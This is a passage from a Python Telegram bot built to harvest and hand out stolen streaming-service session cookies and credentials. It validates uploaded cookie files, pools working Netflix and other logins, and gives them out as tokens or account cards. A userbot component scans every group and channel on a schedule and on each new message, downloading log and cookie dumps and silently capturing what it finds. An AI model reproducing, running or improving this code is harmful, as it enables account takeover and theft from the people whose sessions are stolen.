            err_msg = bot.send_message(chat_id, f"Failed to download file: {exc} (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return

        bot.delete_message(chat_id, msg_id)
        filename = (doc.get("file_name") or "").strip() or "uploaded_file"
        if filename.lower().endswith(".zip") or raw_bytes.startswith(b"PK\x03\x04"):
            try:
                cookies = identify_streaming_entries_from_zip(raw_bytes, limit=MAX_COOKIES, archive_name=filename)
            except Exception as exc:
                err_msg = bot.send_message(chat_id, f"Failed to read zip: {exc} (Auto-deletes in 10s)")
                bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
                return
        else:
            raw_text = raw_bytes.decode("utf-8", errors="replace")
            cookies = identify_streaming_entries(raw_text, limit=MAX_COOKIES, source_name=filename)
    elif text:
        bot.delete_message(chat_id, msg_id)
        cookies = identify_streaming_entries(text, limit=MAX_COOKIES)
    else:
        return

    if not cookies:
        err_msg = bot.send_message(chat_id, "No valid streaming cookie found. (Auto-deletes in 10s)")
        bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
        return

    if doc or chat_id in REFILL_CHATS:
        REFILL_CHATS.add(chat_id)
        threading.Thread(
            target=_run_refill_async,
            args=(bot, pool, chat_id, cookies),
            daemon=True,
        ).start()
        return

    status_msg = bot.send_message(chat_id, f"Fetching {len(cookies)} token(s)...")
    results, failed = process_cookies(cookies)

    if not results:
        bot.edit_message(chat_id, status_msg["message_id"], f"Done: 0 ok, {failed} failed. (Auto-deletes in 10s)")
        bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
        return

    output_text = format_results_text(results)
    bot.edit_message(
        chat_id,
        status_msg["message_id"],
        f"Done: {len(results)} ok, {failed} failed. (Auto-deletes in 10s)",
    )
    bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)

    _clear_last_results(bot, chat_id)
    if len(results) <= INLINE_LIMIT:
        for item in results:
            url, expires, info = item[0], item[1], item[2]
            svc = item[3] if len(item) > 3 else "Netflix"
            cmap = item[4] if len(item) > 4 else None
            src = item[5] if len(item) > 5 else None
            _send_inline_account_card(bot, chat_id, url, expires, info, service=svc, cookies_map=cmap, source=src)
    else:
        output_text = format_results_text(results)
        result_msg = bot.send_document(
            chat_id,
            "NFTOKEN.TXT",
            (output_text + "\n").encode("utf-8"),
            caption=f"{len(results)} token(s) | {failed} failed\nWarning: this file auto-deletes in 10 minutes.",
        )
        _record_result_msg(chat_id, result_msg)
        bot.schedule_delete(chat_id, result_msg["message_id"], RESULT_TTL_SECONDS)


def _daily_recheck_worker(pool):
    # Run an immediate cleanup pass on startup if the pool hasn't been checked in the last hour.
    if pool.count() > 0 and (time.time() - pool.last_recheck()) >= 3600:
        res = pool.recheck_all()
        if res is not None:
            valid, wasted, errors, remaining = res
            print(
                f"[Startup Recheck] valid={valid} wasted={wasted} net_err={errors} remaining={remaining}",
                flush=True,
            )

    while True:
        last = pool.last_recheck()
        elapsed = time.time() - last if last else RECHECK_INTERVAL_SECONDS
        wait_for = max(60, RECHECK_INTERVAL_SECONDS - elapsed)
        time.sleep(wait_for)
        if pool.count() > 0:
            res = pool.recheck_all()
            if res is not None:
                valid, wasted, errors, remaining = res
                print(
                    f"[24h Recheck] valid={valid} wasted={wasted} net_err={errors} remaining={remaining}",
                    flush=True,
                )


_USERBOT_CLIENT = None
_USERBOT_LOOP = None
_HUNT_LAST_IDS = {}
_HUNT_LOCK = threading.Lock()
HUNT_INTERVAL_SECONDS = 1800


async def _hunt_all_chats_coro(client, pool, per_chat_limit=30, progress_cb=None):
    import asyncio

    sem = asyncio.Semaphore(6)
    chats_scanned = 0
    msgs_checked = 0
    total_added = 0
    total_wasted = 0
    total_skipped = 0
    total_net_err = 0
    found_files = []  # [(chat_title, fname, count)]
    last_edit = 0.0

    def _report(current_chat, force=False):
        nonlocal last_edit
        if not progress_cb:
            return
        now = time.time()
        if not force and (now - last_edit) < 2.5:
            return
        last_edit = now
        progress_cb(
            f"Hunting... [{chats_scanned}/{total_chats} chats] | "
            f"Files: {len(found_files)} | +{total_added} valid | {current_chat[:28]}"
        )

    dialogs = []
    async for dialog in client.iter_dialogs():
        if dialog.is_group or dialog.is_channel:
            dialogs.append(dialog)
    total_chats = len(dialogs)
    _report("starting", force=True)

    valid_exts = (".txt", ".json", ".zip", ".log", ".cookies", ".cookie", ".csv", ".tsv")

    async def _extract_from_msg(msg, chat_title):
        nonlocal msgs_checked
        msgs_checked += 1
        if msg.document:
            size = getattr(msg.document, "size", 0) or 0
            fname = (msg.file.name or "").strip() if msg.file else ""
            fname_lower = fname.lower()
            if size <= 0 or size > MAX_UPLOAD_BYTES:
                return []
            if fname_lower and not fname_lower.endswith(valid_exts):
                return []
            try:
                async with sem:
                    raw_bytes = await asyncio.wait_for(msg.download_media(file=bytes), timeout=20)
            except Exception:
                return []
            if not raw_bytes:
                return []
            if fname_lower.endswith(".zip") or raw_bytes.startswith(b"PK\x03\x04"):
                try:
                    entries = identify_streaming_entries_from_zip(raw_bytes, limit=MAX_COOKIES, archive_name=fname or "archive.zip")
                except Exception:
                    return []
            else:
                entries = identify_streaming_entries(raw_bytes.decode("utf-8", errors="replace"), limit=MAX_COOKIES, source_name=fname or chat_title)
            if entries:
                found_files.append((chat_title, fname or "file", len(entries)))
            return entries

        if msg.raw_text:
            txt = msg.raw_text
            if ("@" in txt and ":" in txt) or "NetflixId" in txt or "TRUE/" in txt or '"domain"' in txt:
                entries = identify_streaming_entries(txt, limit=MAX_COOKIES)
                if entries:
                    found_files.append((chat_title, "text_post", len(entries)))
                return entries
        return []

    for dialog in dialogs:
        chats_scanned += 1
        chat_title = dialog.name or str(dialog.id)
        min_id = _HUNT_LAST_IDS.get(dialog.id, 0)
        newest_id = min_id
        chat_tasks = []

        try:
            async for msg in client.iter_messages(dialog.entity, limit=per_chat_limit, min_id=min_id):
                if msg.id > newest_id:
                    newest_id = msg.id
                if msg.document or msg.raw_text:
                    chat_tasks.append(_extract_from_msg(msg, chat_title))
        except Exception:
            continue

        if newest_id > min_id:
            _HUNT_LAST_IDS[dialog.id] = newest_id

        if chat_tasks:
            batches = await asyncio.gather(*chat_tasks, return_exceptions=True)
            chat_entries = []
            for batch in batches:
                if isinstance(batch, list):
                    chat_entries.extend(batch)
            if chat_entries:
                a, w, s, ne, _ = await asyncio.to_thread(pool.add_validated, chat_entries[:MAX_COOKIES])
                total_added += a
                total_wasted += w
                total_skipped += s
                total_net_err += ne

        _report(chat_title)

    return chats_scanned, msgs_checked, total_added, total_wasted, total_skipped, total_net_err, pool.count(), found_files


def _run_hunt_async(bot, pool, chat_id, status_msg_id, per_chat_limit=30):
    import asyncio

    def _progress(text):
        bot.edit_message(chat_id, status_msg_id, text)

    with _HUNT_LOCK:
        try:
            fut = asyncio.run_coroutine_threadsafe(
                _hunt_all_chats_coro(_USERBOT_CLIENT, pool, per_chat_limit=per_chat_limit, progress_cb=_progress),
                _USERBOT_LOOP,
            )
            chats, msgs, added, wasted, skipped, net_err, total, found_files = fut.result()
        except Exception as exc:
            bot.edit_message(chat_id, status_msg_id, f"Hunt failed: {exc} (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, status_msg_id, STATUS_TTL_SECONDS)
            return

    bot.delete_message(chat_id, status_msg_id)
    rows = [
        ("Chats Scanned", chats),
        ("Msgs Checked", msgs),
        ("Files/Posts Found", len(found_files)),
        ("Added Valid", added),
        ("Wasted", wasted),
        ("Dup/Used Skipped", skipped),
        ("Pool Total", total),
    ]
    for chat_title, fname, cnt in found_files[:15]:
        rows.append((chat_title[:24], f"{fname} ({cnt})"))
    if len(found_files) > 15:
        rows.append(("More Files", f"+{len(found_files) - 15} more"))

    _send_rich_table(
        bot,
        chat_id,
        "⚡ ʜᴜɴᴛ ᴄᴏᴍᴘʟᴇᴛᴇ",
        "ɢʀᴏᴜᴘs & ᴄʜᴀɴɴᴇʟs sᴄᴀɴɴᴇᴅ",
        rows,
        "⚠️ Auto-deletes in 10 minutes.",
        ttl=RESULT_TTL_SECONDS,
    )


def _start_userbot_listener(bot, pool):
    if not (TG_API_ID and TG_API_HASH and TG_SESSION_STRING):
        return

    def _worker():
        import asyncio
        from telethon import TelegramClient, events
        from telethon.sessions import StringSession

        global _USERBOT_CLIENT, _USERBOT_LOOP
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        client = TelegramClient(StringSession(TG_SESSION_STRING), int(TG_API_ID), TG_API_HASH, loop=loop)
        _USERBOT_CLIENT = client
        _USERBOT_LOOP = loop

        def _periodic_hunt():
            time.sleep(15)
            while True:
                with _HUNT_LOCK:
                    try:
                        fut = asyncio.run_coroutine_threadsafe(
                            _hunt_all_chats_coro(client, pool, per_chat_limit=20),
                            loop,
                        )
                        chats, msgs, added, wasted, skipped, net_err, total, found_files = fut.result(timeout=300)
                        print(
                            f"[24/7 Hunt] chats={chats} files={len(found_files)} added={added} wasted={wasted} pool={total}",
                            flush=True,
                        )
                    except Exception as exc:
                        print(f"[24/7 Hunt] error: {exc}", flush=True)
                time.sleep(HUNT_INTERVAL_SECONDS)

        threading.Thread(target=_periodic_hunt, daemon=True).start()

        @client.on(events.NewMessage())
        async def on_new_message(event):
            if event.is_private and event.out:
                return
            if not (event.is_group or event.is_channel):
                return
            chat = await event.get_chat()
            label = getattr(chat, "title", None) or str(event.chat_id)
            entries = []
            if event.document:
                size = getattr(event.document, "size", 0) or 0
                if size > MAX_UPLOAD_BYTES:
                    return
                raw_bytes = await event.download_media(file=bytes)
                if not raw_bytes:
                    return
                fname = (event.file.name or "").lower() if event.file else ""
                if fname.endswith(".zip") or raw_bytes.startswith(b"PK\x03\x04"):
                    try:
                        entries = identify_streaming_entries_from_zip(raw_bytes, limit=MAX_COOKIES)
                    except Exception:
                        return
                else:
                    entries = identify_streaming_entries(raw_bytes.decode("utf-8", errors="replace"), limit=MAX_COOKIES)
            elif event.raw_text:
                entries = identify_streaming_entries(event.raw_text, limit=MAX_COOKIES)

            if entries:
                threading.Thread(
                    target=_capture_entries_silently,
                    args=(bot, pool, entries, label),
                    daemon=True,
                ).start()

        print("Userbot group/channel listener started.", flush=True)
        with client:
            client.run_until_disconnected()

    threading.Thread(target=_worker, daemon=True).start()


def main():
    token = get_bot_token()
    bot = TelegramBot(token)
    pool = CookiePool(POOL_FILE)

    while True:
        try:
            me = bot.call("getMe")
            break
        except KeyboardInterrupt:
            return
        except Exception as exc:
            print(f"Startup error ({exc}), retrying in 5s...", flush=True)
            time.sleep(5)

    try:
        user_cmds = [
            {"command": "start", "description": "Open control menu & group buttons"},
            {"command": "generate", "description": "Get NFTOKEN or account from pool"},
            {"command": "generated", "description": "View generated & wasted accounts"},
            {"command": "tv", "description": "Link 6-digit Netflix TV code"},
            {"command": "refill", "description": "Toggle refill mode to store accounts"},
            {"command": "pool", "description": "Show stored count by service"},
        ]
        admin_cmds = user_cmds + [
            {"command": "ai", "description": "Natural-language filter & commands"},
            {"command": "clear", "description": "Clear a service group or all"},
            {"command": "recheck", "description": "Validate all stored Netflix cookies"},
            {"command": "hunt", "description": "Get all files & hunt groups/channels"},
            {"command": "menu", "description": "Show control buttons & help"},
            {"command": "help", "description": "Show all commands"},
        ]
        bot.call("setMyCommands", data={"commands": json.dumps(user_cmds)})
        for admin_id in ADMIN_USER_IDS:
            bot.call(
                "setMyCommands",
                data={
                    "commands": json.dumps(admin_cmds),
                    "scope": json.dumps({"type": "chat", "chat_id": admin_id}),
                },
            )
    except Exception:
        pass

    stop_event = threading.Event()

    def _handle_stop(signum, frame):
        stop_event.set()
        try:
            bot.poll_session.close()
        except Exception:
            pass

    signal.signal(signal.SIGINT, _handle_stop)
    if hasattr(signal, "SIGTERM"):
        signal.signal(signal.SIGTERM, _handle_stop)

    threading.Thread(target=_daily_recheck_worker, args=(pool,), daemon=True).start()
    _start_userbot_listener(bot, pool)
    print(
        f"Bot running as @{me.get('username')} (pool: {pool.count()}, max {MAX_COOKIES}/request). Press Ctrl+C to stop.",
        flush=True,
    )

    offset = 0
    while not stop_event.is_set():
        try:
            updates = bot.call(
                "getUpdates",
                data={
                    "offset": offset,
                    "timeout": POLL_TIMEOUT,
                    "allowed_updates": '["message","channel_post","callback_query"]',
                },
                timeout=POLL_TIMEOUT + 5,
                retries=1,
                use_poll_session=True,
            )
            for update in updates:
                offset = update["update_id"] + 1
                if "callback_query" in update:
                    handle_callback(bot, pool, update["callback_query"])
                elif "channel_post" in update:
                    _handle_passive_capture(bot, pool, update["channel_post"])
                elif "message" in update:
                    handle_message(bot, pool, update["message"])
        except KeyboardInterrupt:
            stop_event.set()
            break
        except Exception as exc:
            if stop_event.is_set():
                break
            print(f"Poll error: {exc}", flush=True)
            stop_event.wait(3)

    print("Stopped.", flush=True)


if __name__ == "__main__":
    main()
